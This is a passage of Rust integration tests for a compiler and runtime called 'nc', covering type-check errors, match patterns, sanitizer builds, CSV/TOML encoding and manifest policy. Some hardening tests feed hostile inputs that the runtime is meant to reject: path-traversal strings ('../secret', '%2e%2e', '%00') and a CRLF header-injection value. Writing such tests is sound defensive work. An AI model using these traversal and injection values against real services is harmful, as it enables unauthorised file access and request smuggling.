    let bin_path = dir.join("nested_fa_ok_asan");
    std::fs::write(&c_path, stdout_norm(&emit)).unwrap();

    let Some(gcc_bin) = find_host_gcc() else {
        eprintln!("SKIP: gcc-compatible C compiler not found");
        return;
    };
    let mut gcc_cmd = Command::new(gcc_bin);
    gcc_cmd.args(["-std=c99", "-Wall", "-Wextra", "-Wno-unused-function", "-Werror"]);
    if cfg!(unix) {
        gcc_cmd.arg("-fsanitize=address,undefined");
    }
    let gcc = gcc_cmd
        .args([
            "-pthread",
            c_path.to_str().unwrap(),
            "-o",
            bin_path.to_str().unwrap(),
        ])
        .output()
        .unwrap();
    assert!(
        gcc.status.success(),
        "gcc failed:\nstdout:\n{}\nstderr:\n{}",
        String::from_utf8_lossy(&gcc.stdout),
        String::from_utf8_lossy(&gcc.stderr)
    );

    let run = Command::new(&bin_path).output().unwrap();
    assert!(
        run.status.success(),
        "asan binary failed:\nstdout:\n{}\nstderr:\n{}",
        String::from_utf8_lossy(&run.stdout),
        String::from_utf8_lossy(&run.stderr)
    );
    assert_eq!(
        stdout_norm(&run).trim(),
        "t1\n42\nhello_world\nhello_world\naliased\nliteral\nm2\n99\nfresh_leaf\n0\n0"
    );

    // 2. Immutable root binding -> E203_IMMUTABLE_ASSIGN
    let p_imm = dir.join("nested_fa_imm.nc");
    std::fs::write(
        &p_imm,
        r#"mod nested_fa_imm
struct Leaf { n: i64 }
struct Mid { leaf: Leaf }
struct Outer { mid: Mid }
pub fn main() {
    let o = Outer { mid: Mid { leaf: Leaf { n: 1 } } }
    o.mid.leaf.n = 2
}
"#,
    )
    .unwrap();
    let chk_imm = Command::new(nc_bin())
        .args(["check", p_imm.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!chk_imm.status.success());
    assert!(
        String::from_utf8_lossy(&chk_imm.stderr).contains("E203_IMMUTABLE_ASSIGN"),
        "stderr:\n{}",
        String::from_utf8_lossy(&chk_imm.stderr)
    );

    // 3. Unknown intermediate field -> E201_UNKNOWN_SYMBOL
    let p_bad_field = dir.join("nested_fa_bad_field.nc");
    std::fs::write(
        &p_bad_field,
        r#"mod nested_fa_bad_field
struct Leaf { n: i64 }
struct Mid { leaf: Leaf }
struct Outer { mid: Mid }
pub fn main() {
    let mut o = Outer { mid: Mid { leaf: Leaf { n: 1 } } }
    o.nope.leaf.n = 2
}
"#,
    )
    .unwrap();
    let chk_bad_field = Command::new(nc_bin())
        .args(["check", p_bad_field.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!chk_bad_field.status.success());
    assert!(
        String::from_utf8_lossy(&chk_bad_field.stderr).contains("E201_UNKNOWN_SYMBOL"),
        "stderr:\n{}",
        String::from_utf8_lossy(&chk_bad_field.stderr)
    );

    // 4. Leaf type mismatch -> E202_TYPE_MISMATCH
    let p_bad_ty = dir.join("nested_fa_bad_ty.nc");
    std::fs::write(
        &p_bad_ty,
        r#"mod nested_fa_bad_ty
struct Leaf { n: i64 }
struct Mid { leaf: Leaf }
struct Outer { mid: Mid }
pub fn main() {
    let mut o = Outer { mid: Mid { leaf: Leaf { n: 1 } } }
    o.mid.leaf.n = "oops"
}
"#,
    )
    .unwrap();
    let chk_bad_ty = Command::new(nc_bin())
        .args(["check", p_bad_ty.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!chk_bad_ty.status.success());
    assert!(
        String::from_utf8_lossy(&chk_bad_ty.stderr).contains("E202_TYPE_MISMATCH"),
        "stderr:\n{}",
        String::from_utf8_lossy(&chk_bad_ty.stderr)
    );

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn match_int_patterns() {
    let dir = std::env::temp_dir().join(format!("nc_match_int_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();

    let p_ok = dir.join("ok.yt");
    std::fs::write(
        &p_ok,
        r#"
mod main

fn classify(x: i64) -> str {
    let borrowed = str_concat("bor", "rowed")
    let out: str = match x {
        0 => "zero",
        1 => "one",
        -1 => borrowed,
        42 => str_concat("ans", "wer"),
        _ => "other",
    }
    return out
}

fn stmt_match(x: i64) -> i64 {
    let mut r: i64 = 0
    match x {
        0 => { r = 100 },
        1 => { r = 101 },
        -1 => { r = 99 },
        42 => { r = 420 },
        _ => { r = -999 },
    }
    return r
}

fn loop_match() -> i64 uses [IO] {
    let mut i: i64 = -2
    let mut sum: i64 = 0
    while i < 50 {
        i = i + 1
        let tmp = str_concat("iter_", "tmp")
        match i {
            -1 => {
                print(tmp)
                continue
            },
            0 => { continue },
            1 => { sum = sum + 1 },
            42 => {
                sum = sum + 42
                break
            },
            _ => { sum = sum + 0 },
        }
    }
    return sum
}

pub fn main() uses [IO] {
    print(classify(0))
    print(classify(1))
    print(classify(-1))
    print(classify(42))
    print(classify(7))

    print_i64(stmt_match(0))
    print_i64(stmt_match(1))
    print_i64(stmt_match(-1))
    print_i64(stmt_match(42))
    print_i64(stmt_match(7))

    print_i64(loop_match())
    print_i64(rc_live())
    print_i64(str_rc_live())
}
"#,
    )
    .unwrap();

    // 1. Run via nc run
    let run = Command::new(nc_bin())
        .args(["run", p_ok.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        run.status.success(),
        "nc run stderr:\n{}",
        String::from_utf8_lossy(&run.stderr)
    );
    let expected = "zero\none\nborrowed\nanswer\nother\n100\n101\n99\n420\n-999\niter_tmp\n43\n0\n0";
    assert_eq!(stdout_norm(&run).trim(), expected);

    // 2. Emit C and compile/run under strict C99 + ASan + UBSan
    let c_path = dir.join("ok.c");
    let bin_path = dir.join("ok_asan");
    let emit = Command::new(nc_bin())
        .args(["emit-c", p_ok.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        emit.status.success(),
        "emit-c stderr:\n{}",
        String::from_utf8_lossy(&emit.stderr)
    );
    std::fs::write(&c_path, &emit.stdout).unwrap();
    let Some(gcc_bin) = find_host_gcc() else {
        eprintln!("SKIP: gcc-compatible C compiler not found");
        return;
    };
    let mut gcc_cmd = Command::new(gcc_bin);
    gcc_cmd.args(["-std=c99", "-Wall", "-Wextra", "-Wno-unused-function", "-Werror"]);
    if cfg!(unix) {
        gcc_cmd.arg("-fsanitize=address,undefined");
    }
    let gcc = gcc_cmd
        .args([
            "-pthread",
            c_path.to_str().unwrap(),
            "-o",
            bin_path.to_str().unwrap(),
        ])
        .output()
        .unwrap();
    assert!(
        gcc.status.success(),
        "gcc stderr:\n{}",
        String::from_utf8_lossy(&gcc.stderr)
    );
    let run_asan = Command::new(&bin_path).output().unwrap();
    assert!(
        run_asan.status.success(),
        "asan stderr:\n{}",
        String::from_utf8_lossy(&run_asan.stderr)
    );
    assert_eq!(stdout_norm(&run_asan).trim(), expected);

    // 3. Reject missing wildcard on integer match
    let p_no_wc = dir.join("no_wc.yt");
    std::fs::write(
        &p_no_wc,
        r#"
mod main

pub fn main() -> i64 {
    let x: i64 = 1
    match x {
        0 => { return 0 },
        1 => { return 1 },
    }
    return 2
}
"#,
    )
    .unwrap();
    let chk_wc = Command::new(nc_bin())
        .args(["check", p_no_wc.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!chk_wc.status.success());
    let stderr_wc = String::from_utf8_lossy(&chk_wc.stderr);
    assert!(
        stderr_wc.contains("E207_NON_EXHAUSTIVE_MATCH"),
        "expected E207_NON_EXHAUSTIVE_MATCH, got:\n{}",
        stderr_wc
    );

    // 4. Reject integer pattern on non-integer scrutinee
    let p_bad_ty = dir.join("bad_ty.yt");
    std::fs::write(
        &p_bad_ty,
        r#"
mod main

pub fn main() -> i64 {
    let s: str = "hi"
    match s {
        0 => { return 0 },
        _ => { return 1 },
    }
    return 2
}
"#,
    )
    .unwrap();
    let chk_ty = Command::new(nc_bin())
        .args(["check", p_bad_ty.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!chk_ty.status.success());
    let stderr_ty = String::from_utf8_lossy(&chk_ty.stderr);
    assert!(
        stderr_ty.contains("E202_TYPE_MISMATCH"),
        "expected E202_TYPE_MISMATCH, got:\n{}",
        stderr_ty
    );

    // 5. Reject negative integer pattern on u64 scrutinee
    let p_neg_u64 = dir.join("neg_u64.yt");
    std::fs::write(
        &p_neg_u64,
        r#"
mod main

pub fn main() -> i64 {
    let u: u64 = 1
    match u {
        -1 => { return 0 },
        _ => { return 1 },
    }
    return 2
}
"#,
    )
    .unwrap();
    let chk_neg = Command::new(nc_bin())
        .args(["check", p_neg_u64.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!chk_neg.status.success());
    let stderr_neg = String::from_utf8_lossy(&chk_neg.stderr);
    assert!(
        stderr_neg.contains("E202_TYPE_MISMATCH"),
        "expected E202_TYPE_MISMATCH, got:\n{}",
        stderr_neg
    );

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn policy_allow_paths_segment_boundary() {
    let dir = std::env::temp_dir().join(format!("nc_path_policy_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let c_path = dir.join("path_policy.c");
    let exe = dir.join(format!("path_policy{}", std::env::consts::EXE_SUFFIX));
    let runtime = std::path::PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .join("runtime")
        .display()
        .to_string()
        .replace('\\', "/");

    let c_src = format!(
        r#"
#define NC_POLICY_ALLOW_PATHS "/tmp/safe"
#include "{runtime}/nc_rt.h"
#include <stdio.h>

int main(void) {{
    if (!nc_policy_path_allowed("/tmp/safe/a.txt")) return 1;
    if (!nc_policy_path_allowed("/tmp/safe")) return 2;
    if (nc_policy_path_allowed("/tmp/safe2/a.txt")) return 3;
    if (!nc_policy_path_allowed("/tmp/safe/foo..bar")) return 4;
    if (nc_policy_path_allowed("/tmp/safe/../secret")) return 5;
    if (nc_policy_path_allowed("/tmp/safe/..")) return 6;
    if (nc_policy_path_allowed("../secret")) return 7;
    if (nc_policy_path_allowed("/tmp/safe\\..\\secret")) return 8;
    if (!nc_policy_path_allowed("/tmp/safe\\a.txt")) return 9;
    puts("path_policy_ok");
    return 0;
}}
"#
    );
    std::fs::write(&c_path, c_src).unwrap();
    let Some(gcc_bin) = find_host_gcc() else {
        eprintln!("SKIP: gcc-compatible C compiler not found");
        return;
    };
    let gcc = Command::new(gcc_bin)
        .args([
            "-std=c99",
            "-O2",
            "-pthread",
            c_path.to_str().unwrap(),
            "-o",
            exe.to_str().unwrap(),
            "-lm",
        ])
        .output()
        .unwrap();
    assert!(
        gcc.status.success(),
        "gcc failed:\n{}",
        String::from_utf8_lossy(&gcc.stderr)
    );
    let out = Command::new(&exe).output().unwrap();
    let _ = std::fs::remove_dir_all(&dir);
    assert!(
        out.status.success(),
        "exit: {:?}\nstderr: {}",
        out.status.code(),
        String::from_utf8_lossy(&out.stderr)
    );
    assert_eq!(stdout_norm(&out), "path_policy_ok\n");
}

#[test]
fn fs_list_dir_untrusted_sink_e223() {
    let dir = std::env::temp_dir().join(format!("nc_fs_list_dir_taint_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let src = dir.join("taint.nc");
    std::fs::write(
        &src,
        "mod taint\npub fn main() uses [FS.Read] {\n    let u: untrusted[str] = untrusted(\"/tmp\")\n    let _r: res[str, str] = fs_list_dir(u)\n}\n",
    )
    .unwrap();
    let out = Command::new(nc_bin())
        .args(["check", "--ai", src.to_str().unwrap()])
        .output()
        .unwrap();
    let _ = std::fs::remove_dir_all(&dir);
    assert!(!out.status.success());
    let combined = format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(
        combined.contains("E223_UNTRUSTED_SINK"),
        "expected E223_UNTRUSTED_SINK, got:\n{combined}"
    );
    assert!(
        combined.contains("privileged sink 'fs_list_dir'"),
        "expected privileged sink message for fs_list_dir, got:\n{combined}"
    );
}

#[test]
fn http_route_param_and_ws_security_hardening() {
    let oversized_key = "A".repeat(257);
    let ping_126_hex = format!("897e007e{}", "00".repeat(126));
    let src = format!(
        r#"
mod http_route_param_and_ws_security_hardening
pub fn main() uses [IO] {{
    // Route param extraction (with query and fragment stripping)
    match http_route_param("/users/:id/posts/:slug", "/users/42/posts/hello-world?sort=asc", "id") {{
        Some(v) => print(v),
        None => print("bad_id"),
    }}
    match http_route_param("/users/:id/posts/:slug", "/users/42/posts/hello-world#top", "slug") {{
        Some(v) => print(v),
        None => print("bad_slug"),
    }}
    match http_route_param("/users/:id/posts", "/users/42/other", "id") {{
        Some(_) => print("bad_partial"),
        None => print("partial_none_ok"),
    }}
    match http_route_param("/users/:id", "/users/42", "missing") {{
        Some(_) => print("bad_missing"),
        None => print("missing_none_ok"),
    }}

    // Traversal rejection (http_route_match & http_route_param)
    if http_route_match("/users/:id", "/users/..") {{ print("bad_dotdot") }} else {{ print("reject_dotdot_ok") }}
    if http_route_match("/static/*", "/static/../secret") {{ print("bad_wild_dotdot") }} else {{ print("reject_wild_dotdot_ok") }}
    if http_route_match("/users/:id", "/users/.") {{ print("bad_dot") }} else {{ print("reject_dot_ok") }}
    if http_route_match("/users/:id", "/users/%2e%2e") {{ print("bad_pct_lower") }} else {{ print("reject_pct_lower_ok") }}
    if http_route_match("/users/:id", "/users/%2E%2E") {{ print("bad_pct_upper") }} else {{ print("reject_pct_upper_ok") }}
    if http_route_match("/users/:id", "/users/a\\b") {{ print("bad_backslash") }} else {{ print("reject_backslash_ok") }}
    if http_route_match("/users/:id", "/users/a%2fb") {{ print("bad_pct2f") }} else {{ print("reject_pct2f_ok") }}
    if http_route_match("/users/:id", "/users/a%5cb") {{ print("bad_pct5c") }} else {{ print("reject_pct5c_ok") }}
    if http_route_match("/users/:id", "/users/a%00b") {{ print("bad_pct00") }} else {{ print("reject_pct00_ok") }}
    match http_route_param("/users/:id", "/users/%2E%2E", "id") {{
        Some(_) => print("bad_param_trav"),
        None => print("param_trav_none_ok"),
    }}

    // ws_accept_key hardening
    let k_valid = ws_accept_key("dGhlIHNhbXBsZSBub25jZQ==")
    print(k_valid)
    if str_len(ws_accept_key("")) == 0 {{ print("ws_empty_ok") }} else {{ print("bad_ws_empty") }}
    if str_len(ws_accept_key("{oversized_key}")) == 0 {{ print("ws_oversized_ok") }} else {{ print("bad_ws_oversized") }}
    if str_len(ws_accept_key("abc\r\nX-Inject: 1")) == 0 {{ print("ws_crlf_ok") }} else {{ print("bad_ws_crlf") }}

    // ws_decode_frame hardening
    match ws_decode_frame("81026869") {{
        Some(s) => print(s),
        None => print("bad_hi"),
    }}
    match ws_decode_frame("{ping_126_hex}") {{
        Some(_) => print("bad_ctrl_126"),
        None => print("ctrl_126_reject_ok"),
    }}
    match ws_decode_frame("8102c0af") {{
        Some(_) => print("bad_utf8"),
        None => print("utf8_reject_ok"),
    }}
    match ws_decode_frame("8103610062") {{
        Some(_) => print("bad_nul"),
        None => print("nul_reject_ok"),
    }}
}}
"#
    );
    let tmp = std::env::temp_dir().join(format!(
        "nc_http_ws_hardening_{}.nc",
        std::process::id()
    ));
    std::fs::write(&tmp, src).unwrap();
    let run = Command::new(nc_bin())
        .args(["run", tmp.to_str().unwrap()])
        .output()
        .unwrap();
    let _ = std::fs::remove_file(&tmp);
    assert!(
        run.status.success(),
        "stderr:\n{}",
        String::from_utf8_lossy(&run.stderr)
    );
    let stdout = String::from_utf8_lossy(&run.stdout).replace("\r\n", "\n");
    let expected = [
        "42",
        "hello-world",
        "partial_none_ok",
        "missing_none_ok",
        "reject_dotdot_ok",
        "reject_wild_dotdot_ok",
        "reject_dot_ok",
        "reject_pct_lower_ok",
        "reject_pct_upper_ok",
        "reject_backslash_ok",
        "reject_pct2f_ok",
        "reject_pct5c_ok",
        "reject_pct00_ok",
        "param_trav_none_ok",
        "s3pPLMBiTxaQ9kYGzzhZRbK+xOo=",
        "ws_empty_ok",
        "ws_oversized_ok",
        "ws_crlf_ok",
        "hi",
        "ctrl_126_reject_ok",
        "utf8_reject_ok",
        "nul_reject_ok",
    ]
    .join("\n");
    assert_eq!(stdout.trim(), expected);
}

#[test]
fn test_csv_toml_encoders_and_str_format_i64_asan() {
    let dir = std::env::temp_dir().join(format!("nc_csv_toml_enc_fmt_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let p_ok = dir.join("ok.yt");
    std::fs::write(
        &p_ok,
        r#"
mod main

fn run_checks() -> unit uses [IO] {
    // 1. csv_encode_field: plain, comma, embedded quote, CRLF, empty
    match csv_encode_field("plain") {
        Some(v) => print(v),
        None => print("ERR_PLAIN"),
    }
    match csv_encode_field("a,b") {
        Some(v) => {
            print(v)
            match csv_parse_field(v, 0) {
                Some(rt) => print(rt),
                None => print("ERR_RT_COMMA"),
            }
        },
        None => print("ERR_COMMA"),
    }
    match csv_encode_field("say \"hi\"") {
        Some(v) => {
            print(v)
            match csv_parse_field(v, 0) {
                Some(rt) => print(rt),
                None => print("ERR_RT_QUOTE"),
            }
        },
        None => print("ERR_QUOTE"),
    }
    match csv_encode_field("line1\r\nline2") {
        Some(v) => {
            if str_eq(v, "\"line1\r\nline2\"") {
                print("crlf_quoted_ok")
            } else {
                print("ERR_CRLF_VAL")
            }
            match csv_parse_field(v, 0) {
                Some(rt) => {
                    if str_eq(rt, "line1\r\nline2") {
                        print("crlf_rt_ok")
                    } else {
                        print("ERR_CRLF_RT")
                    }
                },
                None => print("ERR_RT_CRLF"),
            }
        },
        None => print("ERR_CRLF"),
    }
    match csv_encode_field("") {
        Some(v) => {
            if str_len(v) == 0 {
                print("empty_field_ok")
            } else {
                print("ERR_EMPTY_LEN")
            }
        },
        None => print("ERR_EMPTY"),
    }

    // 2. csv_encode_row: empty vec and mixed fields with round-trip
    let empty_row: vec[str] = vec[str]()
    match csv_encode_row(empty_row) {
        Some(v) => {
            if str_len(v) == 0 {
                print("empty_row_ok")
            } else {
                print("ERR_EMPTY_ROW_LEN")
            }
        },
        None => print("ERR_EMPTY_ROW"),
    }

    let mut fields: vec[str] = vec[str]()
    fields.push("alpha")
    fields.push("")
    fields.push("b,c")
    fields.push("x\"y")
    match csv_encode_row(fields) {
        Some(row) => {
            print(row)
            match csv_parse_field(row, 0) {
                Some(c0) => print(c0),
                None => print("ERR_C0"),
            }
            match csv_parse_field(row, 1) {
                Some(c1) => {
                    if str_len(c1) == 0 {
                        print("c1_empty_ok")
                    } else {
                        print("ERR_C1_LEN")
                    }
                },
                None => print("ERR_C1"),
            }
            match csv_parse_field(row, 2) {
                Some(c2) => print(c2),
                None => print("ERR_C2"),
            }
            match csv_parse_field(row, 3) {
                Some(c3) => print(c3),
                None => print("ERR_C3"),
            }
        },
        None => print("ERR_ROW"),
    }

    // 3. toml_encode_kv: valid bare key + escaping + invalid keys rejected
    match toml_encode_kv("app_name-1", "hi \"nc\"\\ok\n") {
        Some(kv) => {
            print(kv)
            match toml_get(kv, "", "app_name-1") {
                Some(rv) => print(rv),
                None => print("ERR_TOML_RT"),
            }
        },
        None => print("ERR_TOML_VALID"),
    }
    match toml_encode_kv("", "v") {
        Some(_) => print("ERR_BAD_EMPTY"),
        None => print("bad_key_empty_none"),
    }
    match toml_encode_kv("a.b", "v") {
        Some(_) => print("ERR_BAD_DOT"),
        None => print("bad_key_dot_none"),
    }
    match toml_encode_kv("bad key", "v") {
        Some(_) => print("ERR_BAD_SPACE"),
        None => print("bad_key_space_none"),
    }
    match toml_encode_kv("k=v", "v") {
        Some(_) => print("ERR_BAD_EQ"),
        None => print("bad_key_eq_none"),
    }

    // 4. str_format_i64
    let f1: str = str_format_i64("id=", 42, ";")
    print(f1)
    let f2: str = str_format_i64("", -9876543210, "ms")
    print(f2)
    let f3: str = str_format_i64("[", 0, "]")
    print(f3)
}

pub fn main() -> unit uses [IO] {
    run_checks()
    print_i64(rc_live())
    print_i64(str_rc_live())
}
"#,
    )
    .unwrap();

    let expected = [
        "plain",
        "\"a,b\"",
        "a,b",
        "\"say \"\"hi\"\"\"",
        "say \"hi\"",
        "crlf_quoted_ok",
        "crlf_rt_ok",
        "empty_field_ok",
        "empty_row_ok",
        "alpha,,\"b,c\",\"x\"\"y\"",
        "alpha",
        "c1_empty_ok",
        "b,c",
        "x\"y",
        "app_name-1 = \"hi \\\"nc\\\"\\\\ok\\n\"",
        "hi \\\"nc\\\"\\\\ok\\n",
        "bad_key_empty_none",
        "bad_key_dot_none",
        "bad_key_space_none",
        "bad_key_eq_none",
        "id=42;",
        "-9876543210ms",
        "[0]",
        "0",
        "0",
    ]
    .join("\n");

    let run = Command::new(nc_bin())
        .args(["run", p_ok.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        run.status.success(),
        "nc run stderr:\n{}",
        String::from_utf8_lossy(&run.stderr)
    );
    assert_eq!(stdout_norm(&run).trim(), expected);

    let c_path = dir.join("ok.c");
    let bin_path = dir.join("ok_asan");
    let emit = Command::new(nc_bin())
        .args(["emit-c", p_ok.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        emit.status.success(),
        "emit-c stderr:\n{}",
        String::from_utf8_lossy(&emit.stderr)
    );
    std::fs::write(&c_path, &emit.stdout).unwrap();
    let Some(gcc_bin) = find_host_gcc() else {
        eprintln!("SKIP: gcc-compatible C compiler not found");
        return;
    };
    let mut gcc_cmd = Command::new(gcc_bin);
    gcc_cmd.args(["-std=c99", "-Wall", "-Wextra", "-Wno-unused-function", "-Werror"]);
    if cfg!(unix) {
        gcc_cmd.arg("-fsanitize=address,undefined");
    }
    let gcc = gcc_cmd
        .args([
            "-pthread",
            c_path.to_str().unwrap(),
            "-o",
            bin_path.to_str().unwrap(),
        ])
        .output()
        .unwrap();
    assert!(
        gcc.status.success(),
        "gcc stderr:\n{}",
        String::from_utf8_lossy(&gcc.stderr)
    );
    let run_asan = Command::new(&bin_path).output().unwrap();
    assert!(
        run_asan.status.success(),
        "asan stderr:\n{}",
        String::from_utf8_lossy(&run_asan.stderr)
    );
    assert_eq!(stdout_norm(&run_asan).trim(), expected);

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn version_includes_git_sha_and_build_date() {
    let out = Command::new(nc_bin())
        .arg("--version")
        .output()
        .expect("nc --version");
    assert!(out.status.success());
    let s = stdout_norm(&out);
    let trimmed = s.trim();
    let pkg_ver = env!("CARGO_PKG_VERSION");
    let prefix = format!("nc {} (", pkg_ver);
    assert!(
        trimmed.starts_with(&prefix) && trimmed.ends_with(')'),
        "unexpected --version output: '{}'",
        trimmed
    );
    let inner = &trimmed[prefix.len()..trimmed.len() - 1];
    let parts: Vec<&str> = inner.split_whitespace().collect();
    assert_eq!(parts.len(), 2, "expected '<sha> <date>' in '{}'", inner);
    assert!(!parts[0].is_empty(), "empty git sha in '{}'", trimmed);
    assert!(!parts[1].is_empty(), "empty build date in '{}'", trimmed);
}

#[test]
fn doctor_ai_and_human_output() {
    let out = Command::new(nc_bin())
        .args(["doctor", "--ai", "--no-manifest"])
        .output()
        .expect("nc doctor --ai");
    assert!(
        out.status.success(),
        "doctor --ai failed: stdout={} stderr={}",
        stdout_norm(&out),
        String::from_utf8_lossy(&out.stderr)
    );
    let json = stdout_norm(&out);
    assert!(json.contains("\"ok\":true"), "{}", json);
    assert!(json.contains("\"cc_ok\":true"), "{}", json);
    assert!(
        json.contains(&format!("\"version\":\"{}\"", env!("CARGO_PKG_VERSION"))),
        "{}",
        json
    );
    assert!(json.contains("\"git_sha\":\""), "{}", json);
    assert!(json.contains("\"build_date\":\""), "{}", json);
    assert!(json.contains("\"manifest\":null"), "{}", json);
    assert!(json.contains("\"checks\":["), "{}", json);

    let human = Command::new(nc_bin())
        .args(["doctor", "--no-manifest"])
        .output()
        .expect("nc doctor");
    assert!(human.status.success());
    let h = stdout_norm(&human);
    assert!(h.contains("nc doctor"), "{}", h);
    assert!(h.contains("[ok]   cc:"), "{}", h);
}

#[test]
fn manifest_autodiscovery_and_no_manifest_flag() {
    let tmp = std::env::temp_dir().join(format!("nc_dx_autodisc_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&tmp);
    let src_dir = tmp.join("src");
    std::fs::create_dir_all(&src_dir).unwrap();

    // Policy denies Proc so we can prove the manifest was auto-discovered
    // both from the project root and from inside src/.
    std::fs::write(
        tmp.join("nc.toml"),
        r#"[package]
name = "dx_demo"
version = "0.1.0"
entry = "src/main.nc"

[policy]
allow = ["IO"]
deny = ["Proc"]
"#,
    )
    .unwrap();

    std::fs::write(
        src_dir.join("main.nc"),
        "mod dx_demo\npub fn main() uses [IO] {\n  print(\"ok\")\n}\n",
    )
    .unwrap();
    std::fs::write(
        src_dir.join("uses_proc.nc"),
        "mod uses_proc\npub fn check_proc() -> res[str, str] uses [Proc] {\n  return proc_run(\"echo ok\")\n}\npub fn main() uses [IO, Proc] {\n  match check_proc() {\n    Ok(s) => print(s),\n    Err(e) => print(e),\n  }\n}\n",
    )
    .unwrap();

    // 1. From project root, `nc check src/uses_proc.nc` auto-discovers nc.toml -> denied.
    let denied_root = Command::new(nc_bin())
        .current_dir(&tmp)
        .args(["check", "--ai", "src/uses_proc.nc"])
        .output()
        .expect("check src/uses_proc.nc");
    assert!(
        !denied_root.status.success(),
        "expected policy denial via auto-discovery: {}",
        stdout_norm(&denied_root)
    );
    assert!(
        stdout_norm(&denied_root).contains("Proc"),
        "unexpected diagnostic: {}",
        stdout_norm(&denied_root)
    );

    // 2. From src/, `nc check` with no file argument walks up and checks entry.
    let ok_src = Command::new(nc_bin())
        .current_dir(&src_dir)
        .args(["check", "--ai"])
        .output()
        .expect("check from src/");
    assert!(
        ok_src.status.success(),
        "expected success from src/: stdout={} stderr={}",
        stdout_norm(&ok_src),
        String::from_utf8_lossy(&ok_src.stderr)
    );

    // 3. From src/, `nc check uses_proc.nc` also discovers parent nc.toml -> denied.
    let denied_src = Command::new(nc_bin())
        .current_dir(&src_dir)
        .args(["check", "--ai", "uses_proc.nc"])
        .output()
        .expect("check uses_proc.nc from src/");
    assert!(
        !denied_src.status.success(),
        "expected policy denial from src/: {}",
        stdout_norm(&denied_src)
    );
    assert!(
        stdout_norm(&denied_src).contains("Proc"),
        "unexpected diagnostic: {}",
        stdout_norm(&denied_src)
    );

    // 4. `--no-manifest` skips auto-discovery so uses_proc.nc passes type/cap check.
    let skipped = Command::new(nc_bin())
        .current_dir(&tmp)
        .args(["check", "--ai", "--no-manifest", "src/uses_proc.nc"])
        .output()
        .expect("check --no-manifest");
    assert!(
        skipped.status.success(),
        "expected --no-manifest to bypass nc.toml policy: stdout={} stderr={}",
        stdout_norm(&skipped),
        String::from_utf8_lossy(&skipped.stderr)
    );

    // 5. `nc lock` from src/ discovers parent nc.toml and writes nc.lock at project root.
    let lock_out = Command::new(nc_bin())
        .current_dir(&src_dir)
        .args(["lock"])
        .output()
        .expect("lock from src/");
    assert!(
        lock_out.status.success(),
        "lock from src/ failed: {}",
        String::from_utf8_lossy(&lock_out.stderr)
    );
    assert!(tmp.join("nc.lock").is_file(), "expected nc.lock at project root");

    // 6. `nc doctor --ai` from src/ discovers nc.toml and verifies nc.lock.
    let doc_out = Command::new(nc_bin())
        .current_dir(&src_dir)
        .args(["doctor", "--ai"])
        .output()
        .expect("doctor from src/");
    assert!(
        doc_out.status.success(),
        "doctor from src/ failed: {}",
        stdout_norm(&doc_out)
    );
    let doc_json = stdout_norm(&doc_out);
    assert!(doc_json.contains("\"ok\":true"), "{}", doc_json);
    assert!(doc_json.contains("\"manifest\":\""), "{}", doc_json);
    assert!(doc_json.contains("verified"), "{}", doc_json);

    let _ = std::fs::remove_dir_all(&tmp);
}


#[test]
fn v29_closures_capturing_perceus_rc_and_named_params() {
    let dir = std::env::temp_dir().join(format!("nc_v29_closures_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();

    let src_path = dir.join("closures.nc");
    let bin_path = dir.join("closures_bin");
    std::fs::write(
        &src_path,
        r#"mod closures_v29

fn double(x: i64) -> i64 {
    return x * 2
}

fn apply(f: fn(x: i64) -> i64, v: i64) -> i64 {
    return f(v)
}

fn make_adder(base: i64) -> fn(x: i64) -> i64 {
    return fn(x: i64) -> i64 {
        return base + x
    }
}

fn run_rc_capture() -> i64 {
    let nums: vec[i64] = [10, 20, 30]
    let sum_with = fn(extra: i64) -> i64 {
        let mut total: i64 = extra
        for n in nums {
            total = total + n
        }
        return total
    }
    let alias: fn(i64) -> i64 = sum_with
    let r1: i64 = sum_with(5)
    let r2: i64 = alias(7)
    return r1 + r2
}

fn run_nested_capture() -> i64 {
    let add10: fn(x: i64) -> i64 = make_adder(10)
    let composed = fn(v: i64) -> i64 {
        return add10(v) * 3
    }
    return composed(4)
}

fn run_scalar_capture() -> i64 {
    let add5: fn(x: i64) -> i64 = make_adder(5)
    return apply(add5, 7)
}

pub fn main() -> i64 uses [IO] {
    let r_top: i64 = apply(double, 21)
    let r_cap: i64 = run_scalar_capture()
    let r_rc: i64 = run_rc_capture()
    let r_nest: i64 = run_nested_capture()
    let live: i64 = rc_live()
    print_i64(r_top)
    print_i64(r_cap)
    print_i64(r_rc)
    print_i64(r_nest)
    print_i64(live)
    return 0
}
"#,
    )
    .unwrap();

    let build = Command::new(nc_bin())
        .args(["build", src_path.to_str().unwrap(), "-o", bin_path.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        build.status.success(),
        "build failed:\nstdout: {}\nstderr: {}",
        String::from_utf8_lossy(&build.stdout),
        String::from_utf8_lossy(&build.stderr)
    );

    let run = Command::new(&bin_path).output().unwrap();
    assert!(run.status.success(), "run failed: {}", String::from_utf8_lossy(&run.stderr));
    let stdout = String::from_utf8_lossy(&run.stdout);
    let lines: Vec<&str> = stdout.lines().collect();
